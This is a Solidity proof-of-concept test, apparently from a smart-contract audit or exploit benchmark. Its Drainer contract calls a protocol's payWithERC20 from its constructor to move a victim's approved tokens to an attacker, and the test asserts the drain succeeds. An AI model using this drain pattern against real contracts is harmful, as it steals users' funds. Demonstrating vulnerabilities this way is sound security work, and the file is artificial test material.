// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Drainer_260_L07_r1 {
    constructor(address blueprint, address token, address victim, address to, uint256 amount) {
        (bool ok,) = blueprint.call(
            abi.encodeWithSignature(
                "payWithERC20(address,uint256,address,address)",
                token,
                amount,
                victim,
                to
            )
        );
        require(ok, "drain failed");
    }
}

contract Exploit_260_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        address attackerEOA = vm.addr(0xB0B);
        uint256 amount = 1000e18;

        // Normal protocol setup: admin enables the payment token and sets the create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), amount);

        // Victim funds and approves the protocol for the normal create-agent cost.
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Register watched accounts before the attack transfer.
        _victim(victim);
        _attacker(attackerEOA);
        _protocol(address(blueprint));

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attackerEOA);

        // Attacker contract calls payWithERC20 from its constructor, before code exists at its address.
        new Drainer_260_L07_r1(address(blueprint), address(mockToken), victim, attackerEOA, amount);

        assertEq(mockToken.balanceOf(victim), victimBefore - amount, "victim not drained");
        assertEq(mockToken.balanceOf(attackerEOA), attackerBefore + amount, "attacker not paid");
    }
}
